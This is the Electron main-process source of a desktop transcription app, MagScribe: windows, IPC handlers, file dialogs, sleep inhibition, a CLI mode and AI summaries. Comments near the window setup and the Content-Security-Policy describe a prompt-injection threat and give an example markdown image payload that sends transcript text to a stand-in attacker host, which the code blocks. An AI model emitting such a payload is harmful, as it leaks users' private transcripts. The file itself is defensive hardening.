import {
  app,
  BrowserWindow,
  type BrowserWindowConstructorOptions,
  clipboard,
  Menu,
  Notification,
  dialog,
  ipcMain,
  nativeTheme,
  net,
  powerSaveBlocker,
  protocol,
  screen,
  session,
  shell,
} from 'electron';
import { execFile, spawn, type ChildProcess } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import type { Decoded, ExportedAudio, SelectedFile } from './preload';
import { parseCli, renderOutput, USAGE, type CliJob } from './cli';
import { cancelFfmpeg, discardExport, discardStaleExports, exportAudio, extractAudio, ffmpegBinary, isExport } from './audio';
import { pickUiLang, setUiLang, t, UI_LANGS, type UiLang } from './i18n';
import { API_CHUNK_S, LOCAL_CHUNK_S, MAX_BROWSER_DECODE, SAMPLE_RATE } from './pcm';
import { MAX_PROMPT, type AiTask } from './prompts';
import { AI_TASKS, cancelAi, runApi } from './summary';
import { aiSettings, saveAiSettings } from './aiSettings';
import { API_ROLES, parseUpdate, type AiSettings, type ApiRole } from './api';
import { transcribeApi } from './speech';
import {
  cancelPrepare,
  deleteLocal,
  localGpu,
  localStates,
  prepareLocal,
  runLocal,
  stopLocal,
  unloadLocal,
} from './local';
import { MODEL_IDS, type ModelId } from './models';
import { LINKS, type LinkId } from './links';
import { loginShellPath } from './executables';
import {
  AUDIO_EXTENSIONS,
  kindOf,
  SUBTITLE_EXTENSIONS,
  TEXT_EXTENSIONS,
  VIDEO_EXTENSIONS,
  type FileKind,
} from './formats';
import { handleSquirrel } from './squirrel';

// The window is served on a standard, secure scheme of its own rather than file://, so it has a real origin:
// localStorage (theme, language, model, prompts) is keyed by it, and a dev run shares it with the installed app
// (see serveDev). Must be called before `ready`.
const APP_SCHEME = 'app';
const APP_ORIGIN = `${APP_SCHEME}://bundle`;

protocol.registerSchemesAsPrivileged([
  {
    scheme: APP_SCHEME,
    // secure: a secure context, as on https. supportFetchAPI and corsEnabled: the dev server's module scripts.
    privileges: { standard: true, secure: true, supportFetchAPI: true, corsEnabled: true },
  },
]);

// Installing, updating or removing on Windows: shortcuts and the `magscribe` command, then quit (see squirrel.ts).
const squirrel = handleSquirrel();

// Before anything looks a program up: from Finder or the Dock a macOS app gets launchd's bare PATH.
if (process.platform === 'darwin') process.env.PATH = loginShellPath() ?? process.env.PATH;

const MIN_WIDTH = 640;
const MIN_HEIGHT = 520;
const DEFAULT_BOUNDS = { width: 1040, height: 680 };

type WindowBounds = { width: number; height: number; x?: number; y?: number };

const boundsFile = (): string => path.join(app.getPath('userData'), 'window-state.json');

// A saved position can point at a monitor that is no longer attached — drop it and let Electron center the window.
const isOnSomeDisplay = (x: number, y: number, width: number, height: number): boolean =>
  screen
    .getAllDisplays()
    .some(({ workArea: a }) => x < a.x + a.width && x + width > a.x && y < a.y + a.height && y + height > a.y);

const readBounds = (): WindowBounds => {
  try {
    const saved: unknown = JSON.parse(fs.readFileSync(boundsFile(), 'utf-8'));
    if (typeof saved !== 'object' || saved === null) return DEFAULT_BOUNDS;
    const { width, height, x, y } = saved as Partial<WindowBounds>;
    if (typeof width !== 'number' || typeof height !== 'number') return DEFAULT_BOUNDS;

    const bounds: WindowBounds = { width: Math.max(width, MIN_WIDTH), height: Math.max(height, MIN_HEIGHT) };
    if (typeof x === 'number' && typeof y === 'number' && isOnSomeDisplay(x, y, bounds.width, bounds.height)) {
      bounds.x = x;
      bounds.y = y;
    }
    return bounds;
  } catch {
    return DEFAULT_BOUNDS; // no state yet, or the file is unreadable/corrupted
  }
};

const saveBounds = (window: BrowserWindow): void => {
  try {
    fs.writeFileSync(boundsFile(), JSON.stringify(window.getNormalBounds()));
  } catch {
    // losing the window position is not worth blocking the app from closing
  }
};

let mainWindow: BrowserWindow | null = null;
let working = false;
let closing = false; // a close was asked for and the window is showing its own question
let sleepBlocker: number | null = null;
let inhibitor: ChildProcess | null = null;

/**
 * Keeping the machine awake on Linux, because Chromium's own blocker does not.
 *
 * Measured on KDE/Wayland: `powerSaveBlocker.start()` answers with an id and `isStarted()` says true, while
 * nothing at all is registered — Chromium's Wayland backend hangs the inhibitor off the *focused* surface
 * (`zwp_idle_inhibit_manager`, which logs «Cannot inhibit going idle when no window is focused» and carries
 * on). An hour-long transcription is exactly the work people start and then switch away from, often with the
 * window minimised, so that is the case where the promise has to hold and the one where it did not.
 *
 * logind knows no such condition. `cat` is what keeps the inhibitor alive: it holds our pipe, so when this
 * process dies — cleanly or not — the pipe closes, `cat` ends and the inhibitor goes with it. A crash can
 * therefore not leave a machine that refuses to sleep.
 */
const holdInhibitor = (): void => {
  if (process.platform !== 'linux' || inhibitor !== null) return;

  const child = spawn(
    'systemd-inhibit',
    ['--what=idle:sleep', '--mode=block', '--who=MagScribe', '--why=Transcription in progress', 'cat'],
    { stdio: ['pipe', 'ignore', 'ignore'] },
  );
  // No systemd, no binary, no permission: then the blocker above is all there is, and the run still works.
  const forget = (): void => {
    if (inhibitor === child) inhibitor = null;
  };
  child.on('error', forget);
  child.on('exit', forget);
  inhibitor = child;
};

const releaseInhibitor = (): void => {
  inhibitor?.kill();
  inhibitor = null;
};

/** The renderer tells us when a transcription is in flight; the main process guards the machine around it. */
const setWorking = (value: boolean): void => {
  working = value;

  // A long transcription is unattended work — do not let the machine doze off in the middle of it.
  if (working && sleepBlocker === null) {
    sleepBlocker = powerSaveBlocker.start('prevent-app-suspension');
    holdInhibitor();
  }
  if (!working && sleepBlocker !== null) {
    powerSaveBlocker.stop(sleepBlocker);
    sleepBlocker = null;
    releaseInhibitor();
  }
};

/**
 * A window on our own bundle that cannot leave it. `hash` picks the renderer: `#cli` is the command line's.
 *
 * The preload is attached to every navigation this webContents makes, so a page outside the bundle would get
 * the whole window.api — and with it the claude CLI. The summary is markdown from a model that read an
 * untrusted recording, and react-markdown renders https links as clickable. Nothing here ever needs to leave
 * the bundle, so nothing is allowed to.
 */
const openBundle = (options: BrowserWindowConstructorOptions, hash = ''): BrowserWindow => {
  const window = new BrowserWindow({
    ...options,
    webPreferences: {
      preload: path.join(__dirname, 'preload.cjs'),
      contextIsolation: true,
      nodeIntegration: false,
      sandbox: true, // the default, spelled out: the preload below relies on it
      ...options.webPreferences,
    },
  });

  window.webContents.setWindowOpenHandler(() => ({ action: 'deny' }));
  // Not even within the bundle: a relative link in a summary (`[x](chapter2.md)`) would swap the page for a 404 and
  // take the unsaved results with it. Only the page itself may load again (a dev reload).
  window.webContents.on('will-navigate', (event, url) => {
    if (url !== window.webContents.getURL()) event.preventDefault();
  });

  window.loadURL(`${APP_ORIGIN}/index.html${hash}`);
  return window;
};

const createWindow = () => {
  mainWindow = openBundle({
    ...readBounds(), // no saved x/y -> Electron centers the window itself
    minWidth: MIN_WIDTH,
    minHeight: MIN_HEIGHT,
    show: false, // avoid the white flash: shown on ready-to-show below
    backgroundColor: nativeTheme.shouldUseDarkColors ? '#141414' : '#ffffff',
    // The asar holds only the bundle, so the packaged app reads the icon from resources/ (see forge.config.ts).
    icon: app.isPackaged ? path.join(process.resourcesPath, 'icon.png') : path.join(__dirname, '../../assets/icon.png'),
  });

  const window = mainWindow;

  const show = (): void => {
    if (!window.isDestroyed() && !window.isVisible()) window.show();
  };

  window.once('ready-to-show', show);
  // Safety net: with GPU compositing off (see the Vulkan switches above) a hidden window never paints its
  // first frame, so ready-to-show never fires and the app would sit there invisible.
  window.webContents.once('did-finish-load', show);
  window.on('close', (event) => {
    saveBounds(window);
    if (!working) return;

    event.preventDefault();
    // A second click on the system's close button overrides the question, so a renderer that stopped answering
    // can never trap the person inside the app.
    if (closing) {
      setWorking(false);
      window.destroy();
      return;
    }
    closing = true;
    window.webContents.send('close:ask');
  });
  // On macOS the app outlives its window, and so would an ffmpeg, a download or a claude run started from it.
  window.on('closed', cleanup);
  // A crashed renderer has stopped its run; nothing is left to keep the machine awake for.
  window.webContents.on('render-process-gone', () => {
    setWorking(false);
    cleanup();
  });
};

/** Writes and then exits: app.exit does not wait for a pipe, and a cut-off .srt is worse than none. */
const exitWith = (code: number, stream: NodeJS.WriteStream, text: string): void => {
  stream.write(text, () => app.exit(code));
};

// Set while a command-line run is in flight; a second launch is turned away through it.
let cliFail: ((message: string) => void) | null = null;

/**
 * Runs one `--transcribe` job in a hidden window (see headless.ts) and exits: 0 with the result on stdout, or 1
 * with the reason on stderr. The window is where the settings are (localStorage) and where the piece loop runs,
 * the same one a click starts.
 */
const runCli = (job: CliJob): void => {
  let window: BrowserWindow | null = null;
  let finished = false;

  const finish = (code: number, stream: NodeJS.WriteStream, text: string): void => {
    if (finished) return;
    finished = true;
    cleanup(); // app.exit skips will-quit
    exitWith(code, stream, text);
  };
  const fail = (message: string): void => finish(1, process.stderr, `${message}\n`);
  cliFail = fail;

  // Only the hidden window may talk on these; the channels exist in this mode alone.
  const ours = (event: Electron.IpcMainEvent | Electron.IpcMainInvokeEvent): boolean =>
    window !== null && event.sender === window.webContents;

  ipcMain.handle('cli:job', (event) => {
    if (!ours(event)) throw new Error('cli:job: not the command line window');
    return { file: job.file, language: job.language };
  });
  ipcMain.on('cli:log', (event, line: unknown) => {
    if (ours(event) && !finished) process.stderr.write(`${String(line)}\n`);
  });
  ipcMain.on('cli:fail', (event, message: unknown) => {
    if (ours(event)) fail(String(message));
  });
  ipcMain.on('cli:done', (event, text: unknown, segments: unknown) => {
    if (!ours(event)) return;
    if (typeof text !== 'string' || !Array.isArray(segments)) return fail('cli:done: malformed result');
    finish(0, process.stdout, renderOutput(job.format, text, segments));
  });

  setWorking(true); // the same sleep guard a run in the window gets
  window = openBundle({ show: false, webPreferences: { backgroundThrottling: false } }, '#cli');
  window.webContents.on('render-process-gone', (_event, details) => fail(`renderer gone: ${details.reason}`));
};

const rendererRoot = (): string => path.join(__dirname, `../renderer/${MAIN_WINDOW_VITE_NAME}`);

/** Serves the built renderer over app://. Anything resolving outside the bundle directory is refused. */
// What the window actually needs: the bundle itself and the bundled font; models are downloaded by main. The
// point of it is the one real hole — a `![](https://attacker/x?d=…)` in what the model writes back would
// otherwise exfiltrate a slice of the transcript. It goes here and not in a meta tag because index.html is
// also served by the dev server, where react-refresh's inline script would force 'unsafe-inline'.
const CSP = [
  "default-src 'none'",
  "script-src 'self'",
  "style-src 'self' 'unsafe-inline'",
  "img-src 'self' data:",
  "font-src 'self' data:",
  "connect-src 'self'",
  "form-action 'none'",
  "base-uri 'none'",
].join('; ');

const serveBundle = async (request: Request): Promise<Response> => {
  const root = rendererRoot();
  const { pathname } = new URL(request.url);
  const file = path.join(root, decodeURIComponent(pathname));

  // path.join normalises the "..", so this catches both plain and percent-encoded traversal.
  if (file !== root && !file.startsWith(root + path.sep)) return new Response(null, { status: 403 });

  // A missing file rejects instead of answering 404; a rejection here would land in stderr as a bare
  // `net::ERR_FILE_NOT_FOUND`.
  const response = await net.fetch(pathToFileURL(file).toString()).catch(() => null);
  if (response === null) return new Response(null, { status: 404 });
  const headers = new Headers(response.headers);
  headers.set('Content-Security-Policy', CSP);
  return new Response(response.body, { status: response.status, headers });
};

/**
 * A dev run answers app:// from the Vite dev server instead of the bundle. Chromium keys localStorage by origin,
 * so on its own localhost origin a dev window did not see the person's settings; on app://bundle it shares them
 * with the installed app. HMR still works: Vite's client
 * cannot reach a socket on app:// and falls back to the dev server's own address.
 */
const serveDev =
  (devServer: string) =>
  (request: Request): Promise<Response> => {
    const { pathname, search } = new URL(request.url);
    return net.fetch(new URL(`${pathname}${search}`, devServer).toString());
  };

// The renderer never touches the filesystem: it gets a path only from this native dialog.
// Several at once, in the order the dialog hands them over; the window's list puts them in any other.
ipcMain.handle('file:select', async (): Promise<SelectedFile[]> => {
  const { canceled, filePaths } = await dialog.showOpenDialog({
    properties: ['openFile', 'multiSelections'],
    filters: [
      { name: t().filter.video, extensions: VIDEO_EXTENSIONS },
      { name: t().filter.audio, extensions: AUDIO_EXTENSIONS },
      { name: t().filter.subtitles, extensions: SUBTITLE_EXTENSIONS },
      { name: t().filter.text, extensions: TEXT_EXTENSIONS },
    ],
  });
  if (canceled) return [];
  return Promise.all(
    filePaths.map(async (filePath) => ({
      path: filePath,
      name: path.basename(filePath),
      size: (await fs.promises.stat(filePath)).size,
    })),
  );
});

/**
 * A path the window sends: absolute, and a file of a kind the channel works with. The window has its paths from the
 * dialog, a drop or the history, all checked against formats.ts; main holds it to that rather than read whatever
 * a compromised page might name.
 */
const requirePath = (value: unknown, channel: string, kinds: FileKind[]): string => {
  if (typeof value !== 'string' || !path.isAbsolute(value)) throw new Error(`${channel} needs an absolute file path`);
  const kind = kindOf(path.basename(value));
  if (kind === null || !kinds.includes(kind)) throw new Error(`${channel}: not a file it takes`);
  return value;
};

/** A percentage for the window that asked; it may close before the work is done, and then nobody is told. */
const reportTo =
  (sender: Electron.WebContents, channel: string) =>
  (percent: number): void => {
    if (!sender.isDestroyed()) sender.send(channel, percent);
  };

// Both conversions stream their percentage back to the window that asked for them.
ipcMain.handle('audio:extract', (event, filePath: unknown, from: unknown): Promise<Decoded> =>
  extractAudio(
    requirePath(filePath, 'audio:extract', ['media']),
    reportTo(event.sender, 'audio:progress'),
    // Where a resumed run picks up; anything that is not a sane number decodes the file from its start.
    typeof from === 'number' && Number.isFinite(from) && from > 0 ? from : 0,
  ),
);

ipcMain.handle('audio:export', (event, filePath: unknown): Promise<ExportedAudio> =>
  exportAudio(requirePath(filePath, 'audio:export', ['media']), reportTo(event.sender, 'audio:progress')),
);

const requireLanguage = (value: unknown, channel: string): string | null => {
  if (value !== null && (typeof value !== 'string' || !/^[a-z]{2}$/.test(value))) {
    throw new Error(`${channel}: malformed language`);
  }
  return value;
};

// One piece of the recording to the transcription API. The window cuts it; main checks the cut is one it agreed
// to (a stop goes through ai:cancel, like a summary's).
ipcMain.handle('speech:run', (_event, samples: unknown, language: unknown) => {
  if (!(samples instanceof Float32Array) || samples.length === 0 || samples.length > API_CHUNK_S * SAMPLE_RATE) {
    throw new Error('speech:run needs at most one chunk of samples');
  }
  return transcribeApi(samples, requireLanguage(language, 'speech:run'));
});

const requireModel = (value: unknown, channel: string): ModelId => {
  if (!MODEL_IDS.includes(value as ModelId)) throw new Error(`${channel}: unknown model`);
  return value as ModelId;
};

// The local engine (local.ts). Its download reports to the window that asked for it. A binding that fails to load
// counts as no card here: the window still learns what is on disk, and `local:prepare` reports the real error.
ipcMain.handle('local:info', async () => ({ states: await localStates(), gpu: await localGpu().catch(() => false) }));
ipcMain.handle('local:prepare', (event, id: unknown): Promise<string> =>
  prepareLocal(requireModel(id, 'local:prepare'), reportTo(event.sender, 'local:progress')),
);
ipcMain.on('local:unload', () => {
  cancelPrepare();
  unloadLocal();
});
ipcMain.handle('local:delete', (_event, id: unknown): Promise<void> => deleteLocal(requireModel(id, 'local:delete')));
// One piece, as the window cut it; a stop goes through local:stop.
ipcMain.handle('local:run', (_event, samples: unknown, language: unknown) => {
  if (!(samples instanceof Float32Array) || samples.length === 0 || samples.length > LOCAL_CHUNK_S * SAMPLE_RATE) {
    throw new Error('local:run needs at most one piece of samples');
  }
  return runLocal(samples, requireLanguage(language, 'local:run'));
});
ipcMain.on('local:stop', stopLocal);

// Subtitles and text the window opens as they are; a few MB is hours of subtitles, and a huge log would only freeze
// the text panel.
const MAX_DOCUMENT = 5 * 1024 * 1024;

// Without ffmpeg the window decodes the file itself, with the browser's decoder, and for that it needs the
// bytes. Only as far as that decoder can reasonably go: it holds the whole thing in memory at once.
ipcMain.handle('file:bytes', async (_event, filePath: unknown): Promise<Buffer> => {
  const target = requirePath(filePath, 'file:bytes', ['media', 'subtitles', 'text']);
  const { size } = await fs.promises.stat(target);
  if (kindOf(target) !== 'media' && size > MAX_DOCUMENT) throw new Error(t().error.documentTooBig(MAX_DOCUMENT >> 20));
  if (size > MAX_BROWSER_DECODE) throw new Error('too large to decode without ffmpeg');
  return fs.promises.readFile(target);
});

// Where the last save went. Without it every dialog opens in ~/Downloads, however many times in a row the
// person has picked another folder.
const saveDirFile = (): string => path.join(app.getPath('userData'), 'save-dir.txt');
let saveDir: string | null | undefined; // undefined: not read from disk yet

const readSaveDir = (): string | null => {
  if (saveDir !== undefined) return saveDir;

  try {
    const saved = fs.readFileSync(saveDirFile(), 'utf-8').trim();
    // The folder may have been renamed or removed since; the dialog then falls back to the system's choice.
    saveDir = saved !== '' && path.isAbsolute(saved) && fs.statSync(saved).isDirectory() ? saved : null;
  } catch {
    saveDir = null;
  }
  return saveDir;
};

const rememberSaveDir = (target: string): void => {
  saveDir = path.dirname(target);
  try {
    fs.writeFileSync(saveDirFile(), saveDir, 'utf-8');
  } catch {
    // losing it only costs the next dialog its starting folder
  }
};

/** Save dialog; null when the user cancels. It opens where the last save landed. */
const askWhereToSave = async (
  suggestedName: unknown,
  fallback: string,
  filter: Electron.FileFilter,
): Promise<string | null> => {
  const name = typeof suggestedName === 'string' ? suggestedName : fallback;
  const directory = readSaveDir();

  const { canceled, filePath } = await dialog.showSaveDialog({
    defaultPath: directory === null ? name : path.join(directory, name),
    filters: [filter],
  });
  if (canceled || !filePath) return null;

  rememberSaveDir(filePath);
  return filePath;
};

ipcMain.handle('file:save', async (_event, text: unknown, suggestedName: unknown): Promise<boolean> => {
  if (typeof text !== 'string') throw new Error('file:save needs text');

  // The renderer saves .txt and .srt through this one channel, so the dialog filter follows the name it suggested.
  const suffix = typeof suggestedName === 'string' ? path.extname(suggestedName).slice(1).toLowerCase() : '';
  const extension = /^[a-z0-9]{1,8}$/.test(suffix) ? suffix : 'txt';

  const target = await askWhereToSave(suggestedName, `transcript.${extension}`, {
    name: extension.toUpperCase(),
    extensions: [extension],
  });
  if (target === null) return false;

  await fs.promises.writeFile(target, text, 'utf-8');
  return true;
});

/**
 * A folder for many files at once (the translations), opened where the last save landed. The names come from the
 * renderer, so each must be a bare file name; a file already there is replaced only after the user says so.
 */
ipcMain.handle('files:save', async (_event, files: unknown): Promise<number | null> => {
  if (!Array.isArray(files) || files.length === 0) throw new Error('files:save needs files');
  const checked = files.map((entry: unknown) => {
    const { name, text } = (entry ?? {}) as { name?: unknown; text?: unknown };
    if (typeof name !== 'string' || typeof text !== 'string' || name !== path.basename(name) || /^\.*$/.test(name)) {
      throw new Error('files:save: a file needs a bare name and text');
    }
    return { name, text };
  });

  const directory = readSaveDir();
  const { canceled, filePaths } = await dialog.showOpenDialog({
    properties: ['openDirectory', 'createDirectory'],
    ...(directory !== null && { defaultPath: directory }),
  });
  if (canceled || filePaths.length === 0) return null;
  const [folder] = filePaths;

  const taken = checked.filter(({ name }) => fs.existsSync(path.join(folder, name)));
  if (taken.length > 0) {
    const { response } = await dialog.showMessageBox({
      type: 'question',
      buttons: [t().filesDialog.replace, t().filesDialog.cancel],
      defaultId: 1,
      cancelId: 1,
      message: t().filesDialog.title(taken.length),
      detail: taken.map(({ name }) => name).join('\n'),
    });
    if (response !== 0) return null;
  }

  for (const { name, text } of checked) await fs.promises.writeFile(path.join(folder, name), text, 'utf-8');
  rememberSaveDir(path.join(folder, checked[0].name));
  return checked.length;
});

ipcMain.handle('audio:save', async (_event, fromPath: unknown, suggestedName: unknown): Promise<boolean> => {
  // Only the track we just produced may be copied out — the renderer never gets to name arbitrary sources.
  if (typeof fromPath !== 'string' || !isExport(fromPath)) throw new Error('audio:save: unknown source file');

  const target = await askWhereToSave(suggestedName, 'audio.ogg', { name: 'OGG (Opus)', extensions: ['ogg'] });
  if (target === null) return false;

  await fs.promises.copyFile(fromPath, target);
  return true;
});

// The renderer cannot do this itself: its preload is sandboxed, and a sandboxed preload gets only a subset of
// electron (ipcRenderer, contextBridge, webFrame, webUtils, nativeImage, crashReporter) — no clipboard module.
ipcMain.handle('clipboard:write', async (_event, text: unknown): Promise<boolean> => {
  if (typeof text !== 'string') throw new Error('clipboard:write needs text');

  await clipboard.writeText(text); // async since Electron 44, modelled on the W3C API
  // Read it back: on Wayland the selection belongs to whoever claimed it last, so a write can quietly not stick.
  return (await clipboard.readText()) === text;
});

ipcMain.on('theme:set', (_event, theme: unknown) => {
  if (theme !== 'light' && theme !== 'dark' && theme !== 'system') return;
  nativeTheme.themeSource = theme;
  mainWindow?.setBackgroundColor(nativeTheme.shouldUseDarkColors ? '#141414' : '#ffffff');
});

// Stopping a run: the renderer kills its own worker, main kills the conversion it may be sitting in.
ipcMain.on('audio:cancel', cancelFfmpeg);

// The answer to that question. Anything but a clear yes leaves the window alone.
ipcMain.on('close:answer', (_event, quit: unknown) => {
  if (!closing) return; // an answer to a question nobody asked destroys a window mid-run
  closing = false;
  if (quit !== true || mainWindow === null) return;

  setWorking(false);
  saveBounds(mainWindow);
  mainWindow.destroy();
});

ipcMain.on('work:working', (_event, value: unknown) => setWorking(value === true));

// The window's own choice, which may differ from the system locale main started with.
ipcMain.on('lang:set', (_event, lang: unknown) => {
  if (!UI_LANGS.includes(lang as UiLang)) return;
  setUiLang(lang as UiLang);
  setMenu();
});

ipcMain.on('notify', (_event, title: unknown, body: unknown) => {
  if (!Notification.isSupported()) return;

  const notification = new Notification({ title: String(title), body: String(body) });
  notification.on('click', () => mainWindow?.show());
  notification.show();
});

ipcMain.handle('ai:run', (_event, task: unknown, transcript: unknown, prompt: unknown): Promise<string> => {
  // hasOwn, not a truthiness check: AI_TASKS['toString'] would otherwise hand back Object.prototype's method
  // and the window would show its return value as a summary.
  if (typeof task !== 'string' || !Object.hasOwn(AI_TASKS, task)) throw new Error(`ai:run: unknown task ${String(task)}`);
  const run = AI_TASKS[task as AiTask];
  if (typeof transcript !== 'string' || transcript.trim().length === 0) throw new Error('ai:run needs a transcript');

  // The prompt comes from a text box in the settings window: anything odd falls back to the built-in one.
  const edited = typeof prompt === 'string' && prompt.trim().length > 0 ? prompt.trim() : undefined;
  if (edited !== undefined && edited.length > MAX_PROMPT) throw new Error('ai:run: prompt is too long');

  return run(transcript, edited);
});

// A five-minute run the window stopped waiting for; the handler above rejects and the window drops it unread.
ipcMain.on('ai:cancel', cancelAi);

// The engine behind ai:run. The window gets the settings without the key, and a failed save comes back as words
// to show next to the form rather than as a rejection Electron would wrap in its own «Error invoking…» prefix.
ipcMain.handle('ai:settings', (): AiSettings => aiSettings());
type SaveAnswer = { settings: AiSettings } | { error: string };
ipcMain.handle('ai:settings:set', async (_event, update: unknown): Promise<SaveAnswer> => {
  try {
    return { settings: await saveAiSettings(parseUpdate(update)) };
  } catch (error) {
    return { error: error instanceof Error ? error.message : String(error) };
  }
});

// «Перевірити»: one real request to each saved API in use, through the same code as the work
// itself — a second of silence to the transcription (which also shows whether the model sends timestamps), a
// one-word chat to the summary. Each failure is the same sentence the work would have shown.
// «Перевірити» under one API: a second of silence to the transcription, a one-word chat to the summary. The error
// in words, or null when it answered; the role comes from the window, so it is checked against the two there are.
ipcMain.handle('ai:check', async (_event, raw: unknown): Promise<string | null> => {
  const role = API_ROLES.find((value) => value === raw);
  if (!role) throw new Error(`ai:check: unknown API ${String(raw)}`);
  const requests: Record<ApiRole, () => Promise<unknown>> = {
    speech: () => transcribeApi(new Float32Array(SAMPLE_RATE), null),
    summary: () => runApi('Reply with the single word OK.', 'ping'),
  };
  try {
    await requests[role]();
    return null;
  } catch (error) {
    return error instanceof Error ? error.message : String(error);
  }
});

/**
 * macOS: links /usr/local/bin/magscribe to the script in the bundle (resources/bin, see forge.config.ts), the
 * way editors offer their command. The folder belongs to root, so macOS asks for the password; the path rides
 * in argv and `quoted form of` hands it to the shell, so no folder name is ever parsed as code.
 */
const installCommand = (): void => {
  const script = [
    'on run argv',
    'do shell script "mkdir -p /usr/local/bin && ln -sf " & quoted form of (item 1 of argv) & ' +
      '" /usr/local/bin/magscribe" with administrator privileges',
    'end run',
  ];
  const target = path.join(process.resourcesPath, 'bin', 'magscribe');
  execFile('/usr/bin/osascript', [...script.flatMap((line) => ['-e', line]), target], (error, _stdout, stderr) => {
    if (error && stderr.includes('(-128)')) return; // the password prompt was cancelled
    const message = error ? t().menu.installFailed(stderr.trim() || error.message) : t().menu.installed;
    void dialog.showMessageBox({ type: error ? 'error' : 'info', message });
  });
};

/** No menu bar anywhere but macOS, where the app menu and Edit carry Cmd+Q and Cmd+C/V for the text fields. */
const setMenu = (): void => {
  if (process.platform !== 'darwin') return Menu.setApplicationMenu(null);
  const appMenu: Electron.MenuItemConstructorOptions[] = [
    // A dev run has no bundle to link to.
    { label: t().menu.installCli, enabled: app.isPackaged, click: installCommand },
    { type: 'separator' },
    { role: 'hide' },
    { role: 'hideOthers' },
    { role: 'unhide' },
    { type: 'separator' },
    { role: 'quit' },
  ];
  Menu.setApplicationMenu(
    Menu.buildFromTemplate([{ role: 'appMenu', submenu: appMenu }, { role: 'editMenu' }, { role: 'windowMenu' }]),
  );
};

// This method will be called when Electron has finished
// initialization and is ready to create browser windows.
// Some APIs can only be used after this event occurs.
app.on('ready', () => {
  if (squirrel) return;
  // Until the window reports what it is set to, main speaks the system's language.
  setUiLang(pickUiLang(app.getLocale()));
  setMenu();
  // The app is dark unless told otherwise, and this is what the first frame is painted with: the renderer
  // re-asserts the saved choice a moment later, but by then the window must not have flashed white.
  nativeTheme.themeSource = 'dark';

  const cli = parseCli(process.argv.slice(1));
  if (cli === 'help') return exitWith(0, process.stdout, USAGE);
  if (typeof cli === 'string') return exitWith(2, process.stderr, `${cli}\n${USAGE}`);

  // One process per profile: the window and the command line share the model cache and the settings. The
  // `cli` flag tells the instance that holds the lock who knocked — see `second-instance` below.
  if (!app.requestSingleInstanceLock({ cli: cli !== null })) {
    if (cli === null) app.quit();
    else exitWith(1, process.stderr, `${t().cli.busy}\n`);
    return;
  }

  protocol.handle(APP_SCHEME, MAIN_WINDOW_VITE_DEV_SERVER_URL ? serveDev(MAIN_WINDOW_VITE_DEV_SERVER_URL) : serveBundle);
  // Electron grants a page the microphone, the camera, the location and the rest unless told otherwise; the window
  // needs none of them.
  session.defaultSession.setPermissionRequestHandler((_contents, _permission, callback) => callback(false));
  session.defaultSession.setPermissionCheckHandler(() => false);
  discardStaleExports();
  if (cli === null) return createWindow();

  const file = path.resolve(cli.file);
  try {
    if (!fs.statSync(file).isFile()) throw new Error();
  } catch {
    return exitWith(2, process.stderr, `${t().cli.notAFile(file)}\n`);
  }
  if (kindOf(file) !== 'media') return exitWith(2, process.stderr, `${t().cli.notMedia(file)}\n`);
  app.dock?.hide(); // a command-line run is not an app the Dock should bounce for
  runCli({ ...cli, file });
});

// A second launch: a window comes to the front, and a window started during a command-line run hears why it
// did not open. A command line that knocks on a running window is turned away on its own side and needs nothing.
app.on('second-instance', (_event, _argv, _cwd, data) => {
  if ((data as { cli?: unknown } | null)?.cli === true) return;
  if (cliFail !== null) {
    void dialog.showMessageBox({ type: 'info', message: t().cli.guiBlocked });
    return;
  }
  if (mainWindow?.isMinimized()) mainWindow.restore();
  mainWindow?.focus();
});

// Whether the machine has an ffmpeg at all; the window asks once and offers the download page if it has not.
ipcMain.handle('ffmpeg:present', (): boolean => ffmpegBinary() !== null);

// The pages the app opens are constants (links.ts): the window names one, and no address it sends reaches shell.
ipcMain.on('link:open', (_event, id: unknown) => {
  if (typeof id === 'string' && Object.hasOwn(LINKS, id)) void shell.openExternal(LINKS[id as LinkId]);
});

const cleanup = (): void => {
  cancelFfmpeg(); // a conversion still running would outlive the window
  cancelAi(); // and so would a claude run
  cancelPrepare(); // and a model download
  stopLocal();
  discardExport();
  releaseInhibitor(); // the pipe would do it anyway; this is the tidy way out
};

app.on('will-quit', cleanup);

// Quit when all windows are closed, except on macOS. There, it's common
// for applications and their menu bar to stay active until the user quits
// explicitly with Cmd + Q.
app.on('window-all-closed', () => {
  if (process.platform !== 'darwin') {
    app.quit();
  }
});

app.on('activate', () => {
  // On OS X it's common to re-create a window in the app when the
  // dock icon is clicked and there are no other windows open.
  if (BrowserWindow.getAllWindows().length === 0) {
    createWindow();
  }
});
